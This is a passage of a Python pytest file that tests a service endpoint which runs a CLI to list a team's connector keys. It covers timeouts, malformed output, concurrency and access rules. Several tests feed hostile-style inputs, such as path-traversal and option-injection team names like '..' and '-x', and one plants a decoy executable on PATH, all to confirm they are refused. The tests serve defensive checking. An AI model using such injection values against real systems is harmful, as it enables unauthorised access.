    return json.dumps({"ok": True, "command": "connector.keys.list", "request_id": None, "release_id": None, "data": data,
                       "error": None, "schema_version": 1})


def _prints(text: str, then: str = "") -> list[str]:
    """A program that prints ``text`` and ends well, or as ``then`` says."""
    return [sys.executable, "-c", f"import sys; sys.stdout.write(sys.argv[1]); {then}", text]


@pytest.fixture
def read(crew, monkeypatch):  # noqa: F811
    """The read over the crew's computer. ``command`` is the program that it starts in the place of the installation's."""
    monkeypatch.setattr(problems_read, "_teams", like("claudlobby.plane.problems_read._teams", lambda *_: {FLEET: True}))
    client = TestClient(view.create_app(crew.root, package=source_package()))

    def ask(command: list[str] | None = None, query: str = f"?fleet={FLEET}") -> dict:
        if command is not None:
            monkeypatch.setattr(connectors_read, "_command", like("claudlobby.plane.connectors_read._command", lambda *_: command))
        answer = client.get("/api/connectors" + query)
        assert answer.status_code == 200, answer.text
        return answer.json()
    return ask


def _cannot_say(answer: dict) -> bool:
    """The read's "can't tell": its own state, and nothing that could pass for a list."""
    return answer["state"] == "unavailable" and "data" not in answer and set(answer["provenance"]) == {"source", "checked_at"}


def test_the_read_passes_on_the_list_that_the_command_printed(crew, screen, read, fake, tmp_path, monkeypatch):  # noqa: F811
    """The command runs in a process of its own here too, on the same team: the fixture's own program."""
    _works(crew)
    monkeypatch.setenv("PYTHONPATH", str(REPO))
    began = time.monotonic()
    answer = read([sys.executable, "-m", "tests.fixtures.key_crew", str(tmp_path), fake.base, *ASKS])
    assert time.monotonic() - began < connectors_read.SECONDS
    assert answer["state"] == "ok" and set(answer) == {"state", "provenance", "data"}
    assert answer["data"] == screen() and answer["data"]["services"][0]["keys"][0]["state"] == "works"
    _holds_nothing_to_hide(json.dumps(answer), crew, tmp_path)


def test_a_team_without_connectors_is_an_empty_list_and_no_cant_tell(read):
    answer = read(_prints(_went_well(_empty())))
    assert (answer["state"], answer["data"]) == ("ok", _empty())
    assert answer["provenance"]["source"] == "connector keys list" and datetime.fromisoformat(answer["provenance"]["checked_at"])


@pytest.mark.parametrize("command", [
    [sys.executable, "-c", "import sys; sys.exit(4)"],
    _prints(_went_well(_empty()), then="sys.exit(4)"),  # whatever it printed before it failed
    [sys.executable, "-c", "import os, signal; os.kill(os.getpid(), signal.SIGKILL)"],
    ["/nowhere/claudlobby"],
], ids=["it fails", "it fails after a list", "it is killed", "it is not there"])
def test_a_command_that_fails_or_cannot_be_started_leaves_the_read_unable_to_tell(read, command):
    assert _cannot_say(read(command))


def test_the_installations_own_command_that_fails_is_cant_tell_too(crew, read, monkeypatch):  # noqa: F811
    """Nothing stands in for the command here: this team was never applied, so the real one refuses to list its keys."""
    monkeypatch.delenv("CLAUDLOBBY_INSTALLATION", raising=False)
    command = connectors_read._command(crew.root, source_package(), FLEET)
    assert Path(command[0]).is_file() and command[1:] == ["--root", str(crew.root), "--fleet", FLEET, *ASKS]
    assert _cannot_say(read())


def test_a_command_that_takes_too_long_is_ended_with_whatever_it_started(read, tmp_path, monkeypatch):
    monkeypatch.setattr(connectors_read, "SECONDS", 2)
    started = tmp_path / "started"
    program = ("import os, subprocess, sys, time\n"
               "more = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(120)'])\n"
               "open(sys.argv[1], 'w').write(f'{os.getpid()} {more.pid}')\n"
               "time.sleep(120)\n")
    began = time.monotonic()
    assert _cannot_say(read([sys.executable, "-c", program, str(started)]))
    assert time.monotonic() - began < 60

    def ended(pid: str) -> bool:
        state = subprocess.run(["ps", "-o", "stat=", "-p", pid], capture_output=True, text=True).stdout.strip()
        return not state or state.startswith("Z")  # gone, or only waiting to be taken off the list

    until = time.monotonic() + 30
    while not all(map(ended, started.read_text().split())) and time.monotonic() < until:
        time.sleep(0.1)
    assert all(map(ended, started.read_text().split()))


def _gone(pid: int) -> bool:
    state = subprocess.run(["ps", "-o", "stat=", "-p", str(pid)], capture_output=True, text=True).stdout.strip()
    return not state or state.startswith("Z")


def _in_time(holds, seconds: float = 30) -> bool:
    until = time.monotonic() + seconds
    while not (held := holds()) and time.monotonic() < until:
        time.sleep(0.05)
    return held


def test_a_command_that_is_ended_can_end_its_own_calls_first(read, tmp_path, monkeypatch):
    """A question to a bot's session is a process in a session of its own, which no signal to the command's group reaches."""
    monkeypatch.setattr(connectors_read, "SECONDS", 2)
    started = tmp_path / "started"
    program = ("import subprocess, sys, time\n"
               "more = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(120)'], start_new_session=True)\n"
               "open(sys.argv[1], 'w').write(str(more.pid))\n"
               "try:\n    time.sleep(120)\nfinally:\n    more.kill()\n")
    assert _cannot_say(read([sys.executable, "-c", program, str(started)]))
    assert _in_time(lambda: _gone(int(started.read_text())))


def test_a_command_that_prints_without_end_is_ended_when_it_is_no_list_any_more(read, tmp_path):
    started = tmp_path / "started"
    program = ("import os, sys\nopen(sys.argv[1], 'w').write(str(os.getpid()))\n"
               "while True:\n    sys.stdout.write(' ' * 65536)\n")
    began = time.monotonic()
    assert _cannot_say(read([sys.executable, "-c", program, str(started)]))
    assert time.monotonic() - began < connectors_read.SECONDS and _gone(int(started.read_text()))


def test_a_command_whose_answer_this_service_cannot_read_is_ended(crew, monkeypatch):  # noqa: F811
    """As when the service has no descriptor left. The turn is free again at once, not when the command ends by itself."""
    def none_left():
        raise OSError(24, "Too many open files")
    monkeypatch.setattr(connectors_read, "selectors", SimpleNamespace(DefaultSelector=none_left, EVENT_READ=1))
    command = [sys.executable, "-c", "import time; time.sleep(120)"]
    monkeypatch.setattr(connectors_read, "_command", like("claudlobby.plane.connectors_read._command", lambda *_: command))
    began = time.monotonic()
    assert connectors_read.read_connectors(crew.root, source_package(), FLEET) is None and time.monotonic() - began < 30


def test_one_list_is_made_at_a_time_and_few_wait_for_their_turn(crew, monkeypatch, tmp_path):  # noqa: F811
    """Five at once: one is made, two wait, and two are told at once that it can't be told."""
    log = tmp_path / "log"
    program = ("import sys, time\nlog = open(sys.argv[1], 'a', buffering=1)\nlog.write('begins\\n')\ntime.sleep(0.1)\n"
               "log.write('ends\\n')\nsys.stdout.write(sys.argv[2])\n")
    command = [sys.executable, "-c", program, str(log), _went_well(_empty())]
    monkeypatch.setattr(connectors_read, "_command", like("claudlobby.plane.connectors_read._command", lambda *_: command))
    together = threading.Barrier(5)

    def ask(_) -> dict | None:
        together.wait()
        return connectors_read.read_connectors(crew.root, source_package(), FLEET)
    with ThreadPoolExecutor(5) as pool:
        answers = list(pool.map(ask, range(5)))
    assert sorted(answer is None for answer in answers) == [False] * 3 + [True] * 2
    assert log.read_text().split() == ["begins", "ends"] * 3
    assert connectors_read.read_connectors(crew.root, source_package(), FLEET) == _empty()  # every place is free again


def test_a_list_that_has_no_time_left_is_not_begun(crew, monkeypatch, tmp_path):  # noqa: F811
    """It would be ended in the middle of a question to a bot's session, which then stays as long as that session hangs."""
    began = tmp_path / "began"
    monkeypatch.setattr(connectors_read, "_command", like("claudlobby.plane.connectors_read._command", lambda *_: [
        sys.executable, "-c", "import sys; open(sys.argv[1], 'w')", str(began)]))
    monkeypatch.setattr(connectors_read, "SECONDS", connectors_read._LEAST + 0.3)
    with ThreadPoolExecutor(1) as pool:
        with connectors_read._TURN:  # free again after the 0.3 seconds, and long before the 8.3
            asked = pool.submit(connectors_read.read_connectors, crew.root, source_package(), FLEET)
            time.sleep(1)
        assert asked.result() is None
    assert not began.exists()
    assert connectors_read._LEAST > 1.5 * connector_keys_read._LOOK_FOR_A_SCREEN


_NO_LIST = {
    "nothing": "",
    "no JSON": "Traceback (most recent call last):",
    "no answer of a command": json.dumps(["linear"]),
    "an answer without data": json.dumps({"ok": True, "command": "connector.keys.list"}),
    "one that did not go well": json.dumps({"ok": False, "command": "connector.keys.list", "data": _empty()}),
    "another command's": json.dumps({"ok": True, "command": "connector.keys.test", "data": _empty()}),
    "the terminal's form": _went_well({"fleet": FLEET, "keys": [], "sign_ins": [], "github_logins": [], "unread": [],
                                       "record_unusable": None}),
    "another team's": _went_well(_empty("shop")),
    "a part too few": _went_well({part: held for part, held in _empty().items() if part != "could_add"}),
    "a part too many": _went_well({**_empty(), "values": []}),
    "a part of another kind": _went_well({**_empty(), "services": {}}),
    "a row that is none": _went_well({**_empty(), "services": ["linear"]}),
}


@pytest.mark.parametrize("printed", _NO_LIST.values(), ids=list(_NO_LIST))
def test_anything_but_a_list_leaves_the_read_unable_to_tell(read, printed):
    answer = read(_prints(printed))
    assert _cannot_say(answer)
    assert not printed or printed not in json.dumps(answer)  # and nothing of it is passed on


def test_more_than_a_list_can_come_to_is_no_list(read):
    padded = [sys.executable, "-c", "import sys; sys.stdout.write(' ' * (2 * 1024 * 1024) + sys.argv[1])", _went_well(_empty())]
    assert _cannot_say(read(padded))


def test_the_read_is_of_one_team_of_this_installation_and_starts_nothing_for_another(crew, read, monkeypatch):  # noqa: F811
    started: list[str] = []

    def command(_root, _package, fleet):
        started.append(fleet)
        return _prints(_went_well(_empty(fleet)))

    monkeypatch.setattr(connectors_read, "_command", like("claudlobby.plane.connectors_read._command", command))
    for query in ("", "?fleet=", "?fleet=all", "?fleet=shop", "?fleet=-x", "?fleet=a/b", "?fleet=.."):
        answer = read(query=query)
        assert answer["state"] == "unknown" and "data" not in answer, query
    assert started == []
    assert read()["data"] == _empty() and started == [FLEET]
    # Where the applied configuration can't be read, the records say which teams there are, and the command the rest.
    _works(crew)
    monkeypatch.setattr(problems_read, "_teams", like("claudlobby.plane.problems_read._teams", lambda *_: None))
    assert read(query="?fleet=shop")["state"] == "unknown" and read()["state"] == "ok"
    assert started == [FLEET, FLEET]


def test_with_an_installation_the_read_starts_its_launcher_with_the_python_that_names(crew, tmp_path, monkeypatch):  # noqa: F811
    """The path is the one that the installation has for its CLI. A `claudlobby` that PATH finds first is not asked."""
    folder, root = tmp_path.resolve(), crew.root.resolve()
    decoy, python = folder / "decoy", folder / "host-python"
    decoy.mkdir()
    for path, text in ((decoy / "claudlobby", "#!/bin/sh\nexit 0\n"), (python, f'#!/bin/sh\nexec "{sys.executable}" "$@"\n')):
        path.write_text(text)
        path.chmod(0o755)
    monkeypatch.setenv("PATH", f"{decoy}{os.pathsep}{os.environ['PATH']}")
    installation = Installation(folder / "installation", root)
    installation.bin.mkdir(parents=True)
    installation.cli.write_text(f"#!{python}\nimport json, sys\n"
                                f"open({str(folder / 'asked')!r}, 'w').write(json.dumps(sys.argv[1:]))\n"
                                f"sys.stdout.write({_went_well(_empty())!r})\n")
    installation.cli.chmod(0o755)
    package = replace(source_package(), installation=installation)
    asks = ["--root", str(root), "--fleet", FLEET, *ASKS]
    assert connectors_read._command(root, package, FLEET) == [str(python), "-I", "-S", "-B", str(installation.cli), *asks]
    monkeypatch.setattr(problems_read, "_teams", like("claudlobby.plane.problems_read._teams", lambda *_: {FLEET: True}))
    answer = TestClient(view.create_app(root, package=package)).get(f"/api/connectors?fleet={FLEET}").json()
    assert (answer["state"], answer["data"]) == ("ok", _empty())
    assert json.loads((folder / "asked").read_text()) == asks
    # A launcher that is not what the installation put there is not started: the read can't tell.
    installation.cli.chmod(0o777)
    assert _cannot_say(TestClient(view.create_app(root, package=package)).get(f"/api/connectors?fleet={FLEET}").json())


def test_the_service_answers_the_read_without_ever_loading_what_makes_the_list(tmp_path):
    """In a process of its own, as the service is one: what reads the key files and the running bots stays out of it, and
    so does the list's form for a screen."""
    root = plane_root(tmp_path, initialize=True)
    program = f"""
import json, sys
from fastapi.testclient import TestClient
from claudlobby.plane import connectors_read, owner_browser, view
from tests.package_fixtures import source_package

connectors_read._command = lambda *_: {_prints(_went_well(_empty()))!r}
answer = TestClient(view.create_app({str(root)!r}, package=source_package())).get("/api/connectors?fleet={FLEET}").json()
print(json.dumps({{"state": answer["state"], "loaded": sorted(name for name in sys.modules if name.startswith("claudlobby"))}}))
"""
    done = subprocess.run([sys.executable, "-c", program], cwd=REPO, env=constructed_env(), capture_output=True, text=True,
                          timeout=120)
    assert done.returncode == 0, done.stderr
    said = json.loads(done.stdout.splitlines()[-1])
    assert said["state"] == "ok" and "claudlobby.plane.connectors_read" in said["loaded"]
    assert not {"claudlobby.key_listing", "claudlobby.commands.connector_keys_read"} & set(said["loaded"])
    # Nor does either module of the read name them to load.
    for module in (connectors_read, view):
        assert not re.search(r"^\s*(?:from|import)\b.*\b(?:key_listing|connector_keys_read)\b", Path(module.__file__).read_text(),
                             re.MULTILINE)


# --- who may read it --------------------------------------------------------------


def test_a_session_over_the_websites_page_reads_the_connectors_of_its_own_teams_alone(connected_http, monkeypatch):  # noqa: F811
    """The rule of ``keys``: a team of this installation. ``data`` is on this computer's records and is none of them."""
    app, *_ = connected_http
    started: list[str] = []

    def command(_root, _package, fleet):
        started.append(fleet)
        return _prints(_went_well(_empty(fleet)))

    monkeypatch.setattr(connectors_read, "_command", like("claudlobby.plane.connectors_read._command", command))
    monkeypatch.setattr(problems_read, "_teams", like("claudlobby.plane.problems_read._teams", lambda *_: {"engineering": True}))
    with TestClient(app, base_url=HOST) as client:
        lent = lent_login(client, connected_http)
        assert lent.status_code == 200 and lent.json()["session"] == "lent", lent.text
        for token in (lent.json()["token"], login(client, connected_http)["token"]):
            def ask(query, token=token):
                return client.get(PREFIX + "read/connectors" + query, headers=headers(token))

            own = ask("?fleet=engineering")
            assert (own.status_code, own.json()["state"], own.json()["data"]) == (200, "ok", _empty("engineering"))
            for query in ("?fleet=data", "?fleet=nobody", "?fleet=all", ""):
                other = ask(query)
                assert (other.status_code, other.json()["state"]) == (200, "unknown") and "data" not in other.json(), query
            assert ask("?fleet=engineering&bot=one").status_code == 400  # the read takes a team and nothing else
        assert started == ["engineering", "engineering"]
        assert client.get(PREFIX + "read/connectors?fleet=engineering", headers=headers()).status_code == 403
